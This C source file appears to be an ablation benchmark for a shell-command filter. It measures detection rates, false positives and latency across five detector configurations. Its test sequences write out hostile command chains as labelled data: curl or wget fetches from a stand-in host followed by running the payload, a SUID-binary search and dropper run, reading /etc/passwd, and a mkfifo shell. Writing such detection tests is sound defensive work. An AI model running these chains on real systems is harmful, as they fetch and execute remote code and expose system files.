#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

/*
 * Phase 9: ablation study for the paper.
 *
 * Runs the SAME corpus (tests/corpus.h: attacks tagged by evasion group + benign
 * developer commands, plus a held-out benign list and multi-call sequences)
 * through incremental configurations of the shipped pipeline and writes
 * machine-readable results:
 *
 *   C1  AC only                         no canonicalizer, no entropy, no FSM
 *   C2  Canonicalizer + AC
 *   C3  Canonicalizer + AC + Q16.16 entropy
 *   C3F C3 + kill-chain FSM             (extra step: isolates the FSM)
 *   C4  Full: C3 + FSM + hybrid allowlist
 *
 * Every number is measured by this program; nothing is estimated.
 *
 *   benchmark_ablation [--out DIR] [--rounds N]
 *
 * Writes DIR/ablation_summary.csv, ablation_groups.csv, ablation_sequences.csv
 * and ablation.json (default DIR = build/paper-eval). Run from the project root.
 */

#include "aho_corasick.h"
#include "allowlist.h"
#include "canonicalizer.h"
#include "common.h"
#include "hash_table.h"
#include "rules.h"
#include "server.h"

#include "corpus.h"

#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>

/* Benign commands NOT used to build the allowlist: they show what an allowlist costs. */
static const char *HELDOUT[] = {
    "htop", "rg TODO src/", "jq . data.json", "tree -L 2", "lsblk", "lscpu", "nproc",
    "git blame main.c", "git stash list", "git remote -v", "npm audit", "yarn install",
    "pytest -q tests/", "black src/", "eslint .", "tsc --noEmit", "ctest --output-on-failure",
    "valgrind ./a.out", "strace -c ls", "lsof -i :8080", "dig example.com", "traceroute example.com",
    "openssl version", "gpg --list-keys", "history | tail", "alias ll='ls -l'", "man ls",
    "cut -d: -f1 data.txt", "tr a-z A-Z < in.txt", "wc -l file.txt",
};
#define N_HELDOUT (sizeof(HELDOUT) / sizeof(HELDOUT[0]))

/* Multi-call sessions. dt = seconds since the previous call (virtual clock). */
typedef struct { const char *cmd; int dt; } Step;
typedef struct {
    const char *name;
    bool malicious;                 /* ground truth: should the session be flagged? */
    Step steps[6];
} Seq;

static const Seq SEQS[] = {
    { "chain-suid-dropper",    true,  { { "whoami", 0 }, { "find / -perm -4000", 2 }, { "chmod +x x", 3 }, { "./x", 2 }, { NULL, 0 } } },
    { "chain-curl-bash",       true,  { { "id", 0 }, { "ls /etc", 2 }, { "curl -o p http://h.example/p", 4 }, { "bash p", 2 }, { NULL, 0 } } },
    { "chain-wget-run",        true,  { { "uname -a", 0 }, { "netstat -tlnp", 3 }, { "wget http://h.example/p", 3 }, { "chmod +x p", 2 }, { "./p", 1 } } },
    { "chain-compile-run",     true,  { { "env", 0 }, { "ss -an", 5 }, { "gcc -o x x.c", 5 }, { "./x", 2 }, { NULL, 0 } } },
    { "chain-fifo-shell",      true,  { { "ps aux", 0 }, { "cat /etc/passwd", 2 }, { "mkfifo f", 3 }, { "sh f", 2 }, { NULL, 0 } } },
    { "chain-staging-exec",    true,  { { "curl -o a http://h.example/a", 0 }, { "python3 a", 3 }, { NULL, 0 }, { NULL, 0 }, { NULL, 0 } } },
    { "slow-and-low",          true,  { { "whoami", 0 }, { "find / -perm -4000", 40 }, { "chmod +x x", 40 }, { "./x", 40 }, { NULL, 0 } } },
    { "isolated-recon",        false, { { "whoami", 0 }, { NULL, 0 }, { NULL, 0 }, { NULL, 0 }, { NULL, 0 } } },
    { "recon-trio",            false, { { "whoami", 0 }, { "id", 2 }, { "uname -a", 2 }, { NULL, 0 }, { NULL, 0 } } },
    { "dev-build-test",        false, { { "git status", 0 }, { "make -j4", 5 }, { "./test", 20 }, { NULL, 0 }, { NULL, 0 } } },
    { "inspect-system",        false, { { "ps aux", 0 }, { "df -h", 2 }, { "ls /etc", 2 }, { "uptime", 2 }, { NULL, 0 } } },
    { "fetch-and-parse",       false, { { "curl -s https://api.example.com/v1/items", 0 }, { "ls", 5 }, { NULL, 0 }, { NULL, 0 }, { NULL, 0 } } },
    { "script-run-bash",       false, { { "chmod +x script.sh", 0 }, { "./script.sh", 3 }, { NULL, 0 }, { NULL, 0 }, { NULL, 0 } } },
    { "download-then-python",  false, { { "wget https://example.com/data.csv", 0 }, { "python3 analyze.py data.csv", 10 }, { NULL, 0 }, { NULL, 0 }, { NULL, 0 } } },
};
#define N_SEQ (sizeof(SEQS) / sizeof(SEQS[0]))

typedef struct {
    const char *id, *label;
    unsigned disable;
    bool fsm, hybrid;
} Config;

static const Config CONFIGS[] = {
    { "C1",  "AC only",                                 CAGE_NO_CANON | CAGE_NO_ENTROPY, false, false },
    { "C2",  "Canonicalizer + AC",                      CAGE_NO_ENTROPY,                 false, false },
    { "C3",  "Canonicalizer + AC + Q16.16 entropy",     0,                               false, false },
    { "C3F", "C3 + kill-chain FSM",                     0,                               true,  false },
    { "C4",  "Full: C3 + FSM + hybrid allowlist",       0,                               true,  true  },
};
#define N_CFG (sizeof(CONFIGS) / sizeof(CONFIGS[0]))

#define MAX_GROUPS 16

typedef struct {
    size_t tp, fp, tn, fn;
    size_t held_fp;                         /* held-out benign denied */
    const char *group[MAX_GROUPS];
    size_t g_total[MAX_GROUPS], g_hit[MAX_GROUPS];
    size_t ng;
    size_t seq_tp, seq_fp, seq_tn, seq_fn;
    unsigned char seq_flag[N_SEQ];          /* 1 = flagged */
    double p50, p95, p99, max, mean;
    size_t samples;
} Result;

static uint64_t now_ns(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + (uint64_t)ts.tv_nsec;
}

static int cmp_u64(const void *a, const void *b)
{
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return x < y ? -1 : x > y;
}

static double ratio(size_t a, size_t b) { return b ? (double)a / (double)b : 0.0; }

/* Build the allowlist an operator would write for the benign workload: the command word of every segment. */
static Allowlist *build_allowlist(void)
{
    Allowlist *a = allowlist_create();
    size_t i;
    if (!a) return NULL;
    for (i = 0; i < N_BENIGN; i++) {
        char buf[MAX_PAYLOAD_LEN];
        size_t len = strlen(BENIGN[i]), tl, p = 0;
        unsigned fl;
        memcpy(buf, BENIGN[i], len + 1);
        tl = canon_normalize(buf, len, 0, &fl);
        while (p < tl) {
            size_t s, e;
            while (p < tl && strchr(";|&\n`()", buf[p])) p++;
            s = p;
            while (p < tl && !strchr(";|&\n`()", buf[p])) p++;
            e = p;
            while (s < e && (buf[s] == ' ' || buf[s] == '\t')) s++;
            for (;;) {                                   /* skip leading VAR=value words */
                size_t w = s;
                while (w < e && buf[w] != ' ' && buf[w] != '\t') w++;
                if (w == e || !memchr(buf + s, '=', w - s) || buf[s] == '.' || buf[s] == '/') break;
                s = w;
                while (s < e && (buf[s] == ' ' || buf[s] == '\t')) s++;
            }
            if (s < e) {
                char w[ALLOWLIST_ENTRY_MAX];
                size_t n = 0;
                while (s + n < e && buf[s + n] != ' ' && buf[s + n] != '\t' && n < sizeof(w) - 1) n++;
                memcpy(w, buf + s, n);
                w[n] = '\0';
                if (!allowlist_approves(a, w, n, NULL, 0) && !allowlist_add(a, w)) { allowlist_destroy(a); return NULL; }
            }
        }
    }
    return a;
}

static void policy_for(const Config *c, const AhoCorasickAutomaton *ac, const Allowlist *al, CagePolicy *p)
{
    memset(p, 0, sizeof(*p));
    p->rules = ac;
    p->mode = c->hybrid ? CAGE_MODE_HYBRID : CAGE_MODE_BLOCKLIST;
    p->allowlist = al;
    p->disable = c->disable;
}

/* Verdict for one command in a brand-new session. */
static bool denied_fresh(const Config *c, const CagePolicy *pol, SessionLedger *led, const char *cmd,
                         unsigned long *counter)
{
    static CageVerdict v;
    char id[32];
    snprintf(id, sizeof(id), "s%lu", (*counter)++);
    cage_inspect_session(pol, led, id, c->fsm, cmd, strlen(cmd), false, 1000, &v);
    return v.deny;
}

static void evaluate(const Config *c, const AhoCorasickAutomaton *ac, const Allowlist *al, int rounds,
                     Result *r)
{
    CagePolicy pol;
    SessionLedger *led = session_ledger_init();
    unsigned long ctr = 0;
    size_t i, g, k;
    uint64_t *samp;
    uint64_t sum = 0;
    size_t n = 0;

    memset(r, 0, sizeof(*r));
    policy_for(c, ac, al, &pol);

    for (i = 0; i < N_ATTACKS; i++) {
        bool hit = denied_fresh(c, &pol, led, ATTACKS[i].cmd, &ctr);
        for (g = 0; g < r->ng; g++)
            if (strcmp(r->group[g], ATTACKS[i].group) == 0) break;
        if (g == r->ng) { r->group[r->ng++] = ATTACKS[i].group; }
        r->g_total[g]++;
        if (hit) { r->tp++; r->g_hit[g]++; } else r->fn++;
    }
    for (i = 0; i < N_BENIGN; i++) {
        if (denied_fresh(c, &pol, led, BENIGN[i], &ctr)) {
            r->fp++;
            if (getenv("ABLATION_DEBUG")) fprintf(stderr, "[%s] FP: %s\n", c->id, BENIGN[i]);
        } else r->tn++;
    }
    for (i = 0; i < N_HELDOUT; i++)
        if (denied_fresh(c, &pol, led, HELDOUT[i], &ctr)) r->held_fp++;

    for (i = 0; i < N_SEQ; i++) {
        char id[32];
        time_t t = 1000;
        bool flagged = false;
        snprintf(id, sizeof(id), "seq%zu", i);
        for (k = 0; k < 6 && SEQS[i].steps[k].cmd; k++) {
            static CageVerdict v;
            t += SEQS[i].steps[k].dt;
            if (session_is_quarantined(led, id)) { flagged = true; break; }
            cage_inspect_session(&pol, led, id, c->fsm, SEQS[i].steps[k].cmd, strlen(SEQS[i].steps[k].cmd),
                                 false, t, &v);
            if (v.deny) flagged = true;
        }
        if (session_is_quarantined(led, id)) flagged = true;
        r->seq_flag[i] = flagged;
        if (SEQS[i].malicious) { if (flagged) r->seq_tp++; else r->seq_fn++; }
        else                   { if (flagged) r->seq_fp++; else r->seq_tn++; }
    }
    session_ledger_destroy(led);

    /* latency: every attack and benign command, `rounds` times, one timed call each */
    samp = malloc((size_t)rounds * (N_ATTACKS + N_BENIGN) * sizeof(*samp));
    led = session_ledger_init();
    if (!samp || !led) { fprintf(stderr, "out of memory\n"); exit(2); }
    ctr = 0;
    for (k = 0; k < (size_t)rounds; k++) {
        for (i = 0; i < N_ATTACKS + N_BENIGN; i++) {
            const char *cmd = i < N_ATTACKS ? ATTACKS[i].cmd : BENIGN[i - N_ATTACKS];
            static CageVerdict v;
            char id[32];
            uint64_t t0, t1;
            snprintf(id, sizeof(id), "l%zu", i);        /* stable ids: no bucket creation after round 1 */
            t0 = now_ns();
            cage_inspect_session(&pol, led, id, c->fsm, cmd, strlen(cmd), false, 1000, &v);
            t1 = now_ns();
            samp[n++] = t1 - t0;
            sum += t1 - t0;
        }
    }
    qsort(samp, n, sizeof(*samp), cmp_u64);
    r->samples = n;
    r->p50 = (double)samp[n / 2] / 1000.0;
    r->p95 = (double)samp[n * 95 / 100] / 1000.0;
    r->p99 = (double)samp[n * 99 / 100] / 1000.0;
    r->max = (double)samp[n - 1] / 1000.0;
    r->mean = (double)sum / (double)n / 1000.0;
    free(samp);
    session_ledger_destroy(led);
}

static const char *group_name(const char *g) { return strcmp(g, "gtfo") == 0 ? "gtfobins" : g; }

static FILE *open_out(const char *dir, const char *name)
{
    char path[512];
    FILE *f;
    snprintf(path, sizeof(path), "%s/%s", dir, name);
    f = fopen(path, "w");
    if (!f) { fprintf(stderr, "cannot write %s: %s\n", path, strerror(errno)); exit(2); }
    return f;
}

/* JSON string content (no quotes) for `s`; ASCII only, so the file is valid for any JSON reader. */
static void put_json(FILE *f, const char *s)
{
    for (; *s; s++) {
        unsigned char c = (unsigned char)*s;
        if (c == '"' || c == '\\') fprintf(f, "\\%c", (char)c);
        else if (c == '\n') fputs("\\n", f);
        else if (c == '\r') fputs("\\r", f);
        else if (c == '\t') fputs("\\t", f);
        else if (c < 0x20 || c >= 0x7f) fprintf(f, "\\u%04x", c);
        else fputc((char)c, f);
    }
}

/* One JSON object per line: {"label":1|0,"group":"..","cmd":".."} - the corpus for bench/compare_baselines.py. */
static int dump_corpus(const char *path)
{
    FILE *f = fopen(path, "w");
    size_t i;
    if (!f) { fprintf(stderr, "cannot write %s: %s\n", path, strerror(errno)); return 2; }
    for (i = 0; i < N_ATTACKS; i++) {
        fprintf(f, "{\"label\":1,\"group\":\"%s\",\"cmd\":\"", group_name(ATTACKS[i].group));
        put_json(f, ATTACKS[i].cmd);
        fputs("\"}\n", f);
    }
    for (i = 0; i < N_BENIGN; i++) {
        fputs("{\"label\":0,\"group\":\"benign\",\"cmd\":\"", f);
        put_json(f, BENIGN[i]);
        fputs("\"}\n", f);
    }
    fclose(f);
    return 0;
}

int main(int argc, char **argv)
{
    const char *out = "build/paper-eval";
    int rounds = 200, i;
    AhoCorasickAutomaton *ac = ac_init();
    RulesStats rs = { 0, 0, 0 };
    Allowlist *al;
    static Result res[N_CFG];
    size_t c, g, k;
    FILE *fs, *fg, *fq, *fj;
    size_t trie_nodes, ac_bytes, trie256_bytes;
    char path[512];

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--out") == 0 && i + 1 < argc) out = argv[++i];
        else if (strcmp(argv[i], "--rounds") == 0 && i + 1 < argc) rounds = atoi(argv[++i]);
        else if (strcmp(argv[i], "--dump-corpus") == 0 && i + 1 < argc) return dump_corpus(argv[++i]);
        else { fprintf(stderr, "usage: benchmark_ablation [--out DIR] [--rounds N] | --dump-corpus FILE\n"); return 2; }
    }
    if (rounds < 1) rounds = 1;
    if (!ac || !rules_load_dir(ac, "rules", &rs)) { fprintf(stderr, "cannot load rules/ (run from the project root)\n"); return 2; }
    ac_build_failure_links(ac);
    al = build_allowlist();
    if (!al) { fprintf(stderr, "cannot build allowlist\n"); return 2; }

    snprintf(path, sizeof(path), "mkdir -p '%s'", out);
    if (mkdir("build", 0777) != 0 && errno != EEXIST) { perror("mkdir build"); return 2; }
    if (mkdir(out, 0777) != 0 && errno != EEXIST) { perror("mkdir out"); return 2; }

    for (c = 0; c < N_CFG; c++)
        evaluate(&CONFIGS[c], ac, al, rounds, &res[c]);

    trie_nodes = (size_t)ac->total_nodes;
    ac_bytes = ac_memory_bytes(ac);
    trie256_bytes = trie_nodes * 256u * sizeof(void *);

    /* ---- console ---- */
    printf("THE_CAGE ablation study: %zu attacks, %zu benign, %zu held-out benign, %zu sequences, %d patterns, %d rounds (%zu timed calls per config)\n",
           N_ATTACKS, N_BENIGN, N_HELDOUT, N_SEQ, ac->pattern_count, rounds, res[0].samples);
    printf("allowlist for C4: %zu prefixes derived from the benign list (held-out list is NOT in it)\n\n", allowlist_count(al));
    printf("%-4s %-38s %3s %3s %3s %3s  %6s %6s %6s  %9s  %7s %7s %7s %8s\n", "id", "config", "TP", "FP", "TN", "FN",
           "prec", "recall", "F1", "heldoutFP", "p50us", "p95us", "p99us", "maxus");
    for (c = 0; c < N_CFG; c++) {
        const Result *r = &res[c];
        double p = ratio(r->tp, r->tp + r->fp), rc = ratio(r->tp, r->tp + r->fn);
        double f1 = (p + rc) > 0 ? 2 * p * rc / (p + rc) : 0;
        printf("%-4s %-38s %3zu %3zu %3zu %3zu  %6.4f %6.4f %6.4f  %4zu/%-4zu  %7.2f %7.2f %7.2f %8.2f\n", CONFIGS[c].id, CONFIGS[c].label,
               r->tp, r->fp, r->tn, r->fn, p, rc, f1, r->held_fp, N_HELDOUT, r->p50, r->p95, r->p99, r->max);
    }
    printf("\ndetection rate by evasion group (detected/total)\n%-9s", "group");
    for (c = 0; c < N_CFG; c++) printf(" %8s", CONFIGS[c].id);
    printf("\n");
    for (g = 0; g < res[0].ng; g++) {
        printf("%-9s", group_name(res[0].group[g]));
        for (c = 0; c < N_CFG; c++) {
            char cell[24];
            snprintf(cell, sizeof(cell), "%zu/%zu", res[c].g_hit[g], res[c].g_total[g]);
            printf(" %8s", cell);
        }
        printf("\n");
    }
    printf("\nmulti-call sequences flagged (attack sequences caught / benign sequences wrongly flagged)\n");
    for (c = 0; c < N_CFG; c++) {
        size_t na = res[c].seq_tp + res[c].seq_fn, nb = res[c].seq_fp + res[c].seq_tn;
        printf("%-4s attacks caught %zu/%zu   benign flagged %zu/%zu\n", CONFIGS[c].id, res[c].seq_tp, na, res[c].seq_fp, nb);
    }
    printf("\nautomaton memory (shipped rules): compact DFA %zu bytes; an uncompressed 256-pointer trie of the same %zu nodes: %zu bytes (%.1fx)\n",
           ac_bytes, trie_nodes, trie256_bytes, (double)trie256_bytes / (double)ac_bytes);

    /* ---- files ---- */
    fs = open_out(out, "ablation_summary.csv");
    fprintf(fs, "config_id,config,tp,fp,tn,fn,precision,recall,f1,heldout_benign_fp,heldout_benign_n,seq_attacks_caught,seq_attacks_total,seq_benign_flagged,seq_benign_total,"
                "latency_mean_us,latency_p50_us,latency_p95_us,latency_p99_us,latency_max_us,latency_samples,automaton_bytes,trie256_bytes,trie_nodes\n");
    for (c = 0; c < N_CFG; c++) {
        const Result *r = &res[c];
        double p = ratio(r->tp, r->tp + r->fp), rc = ratio(r->tp, r->tp + r->fn);
        double f1 = (p + rc) > 0 ? 2 * p * rc / (p + rc) : 0;
        fprintf(fs, "%s,\"%s\",%zu,%zu,%zu,%zu,%.6f,%.6f,%.6f,%zu,%zu,%zu,%zu,%zu,%zu,%.3f,%.3f,%.3f,%.3f,%.3f,%zu,%zu,%zu,%zu\n",
                CONFIGS[c].id, CONFIGS[c].label, r->tp, r->fp, r->tn, r->fn, p, rc, f1, r->held_fp, N_HELDOUT,
                r->seq_tp, r->seq_tp + r->seq_fn, r->seq_fp, r->seq_fp + r->seq_tn,
                r->mean, r->p50, r->p95, r->p99, r->max, r->samples, ac_bytes, trie256_bytes, trie_nodes);
    }
    fclose(fs);

    fg = open_out(out, "ablation_groups.csv");
    fprintf(fg, "config_id,group,detected,total,detection_rate\n");
    for (c = 0; c < N_CFG; c++)
        for (g = 0; g < res[c].ng; g++)
            fprintf(fg, "%s,%s,%zu,%zu,%.6f\n", CONFIGS[c].id, group_name(res[c].group[g]), res[c].g_hit[g],
                    res[c].g_total[g], ratio(res[c].g_hit[g], res[c].g_total[g]));
    fclose(fg);

    fq = open_out(out, "ablation_sequences.csv");
    fprintf(fq, "sequence,malicious");
    for (c = 0; c < N_CFG; c++) fprintf(fq, ",%s_flagged", CONFIGS[c].id);
    fprintf(fq, "\n");
    for (k = 0; k < N_SEQ; k++) {
        fprintf(fq, "%s,%d", SEQS[k].name, SEQS[k].malicious ? 1 : 0);
        for (c = 0; c < N_CFG; c++) fprintf(fq, ",%d", res[c].seq_flag[k]);
        fprintf(fq, "\n");
    }
    fclose(fq);

    fj = open_out(out, "ablation.json");
    fprintf(fj, "{\n  \"corpus\": {\"attacks\": %zu, \"benign\": %zu, \"heldout_benign\": %zu, \"sequences\": %zu, \"patterns\": %d},\n",
            N_ATTACKS, N_BENIGN, N_HELDOUT, N_SEQ, ac->pattern_count);
    fprintf(fj, "  \"rounds\": %d,\n  \"allowlist_prefixes\": %zu,\n", rounds, allowlist_count(al));
    fprintf(fj, "  \"memory\": {\"automaton_bytes\": %zu, \"trie_nodes\": %zu, \"uncompressed_256_pointer_trie_bytes\": %zu},\n",
            ac_bytes, trie_nodes, trie256_bytes);
    fprintf(fj, "  \"configs\": [\n");
    for (c = 0; c < N_CFG; c++) {
        const Result *r = &res[c];
        double p = ratio(r->tp, r->tp + r->fp), rc = ratio(r->tp, r->tp + r->fn);
        double f1 = (p + rc) > 0 ? 2 * p * rc / (p + rc) : 0;
        fprintf(fj, "    {\"id\": \"%s\", \"label\": \"%s\", \"tp\": %zu, \"fp\": %zu, \"tn\": %zu, \"fn\": %zu, "
                    "\"precision\": %.6f, \"recall\": %.6f, \"f1\": %.6f, \"heldout_benign_fp\": %zu,\n"
                    "     \"sequences\": {\"attacks_caught\": %zu, \"attacks_total\": %zu, \"benign_flagged\": %zu, \"benign_total\": %zu},\n"
                    "     \"latency_us\": {\"mean\": %.3f, \"p50\": %.3f, \"p95\": %.3f, \"p99\": %.3f, \"max\": %.3f, \"samples\": %zu},\n"
                    "     \"groups\": {",
                CONFIGS[c].id, CONFIGS[c].label, r->tp, r->fp, r->tn, r->fn, p, rc, f1, r->held_fp,
                r->seq_tp, r->seq_tp + r->seq_fn, r->seq_fp, r->seq_fp + r->seq_tn,
                r->mean, r->p50, r->p95, r->p99, r->max, r->samples);
        for (g = 0; g < r->ng; g++)
            fprintf(fj, "%s\"%s\": {\"detected\": %zu, \"total\": %zu}", g ? ", " : "", group_name(r->group[g]),
                    r->g_hit[g], r->g_total[g]);
        fprintf(fj, "}}%s\n", c + 1 < N_CFG ? "," : "");
    }
    fprintf(fj, "  ]\n}\n");
    fclose(fj);

    printf("\nwrote %s/ablation_summary.csv, ablation_groups.csv, ablation_sequences.csv, ablation.json\n", out);
    allowlist_destroy(al);
    ac_destroy(ac);
    return 0;
}
